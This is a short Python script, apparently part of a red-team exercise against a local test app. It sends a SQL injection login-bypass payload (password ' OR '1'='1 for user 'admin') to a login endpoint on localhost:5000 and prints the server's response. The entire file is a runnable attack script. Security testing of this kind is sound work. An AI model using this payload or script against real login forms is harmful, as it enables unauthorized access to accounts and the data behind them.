import requests

def attack_sql_injection():
    url = "http://localhost:5000/login"
    payload = {
        "username": "admin",
        "password": "' OR '1'='1"
    }
    response = requests.post(url, data=payload)
    print(f"[RED] Status: {response.status_code}")
    print(f"[RED] Response: {response.text}")

if __name__ == "__main__":
    attack_sql_injection()
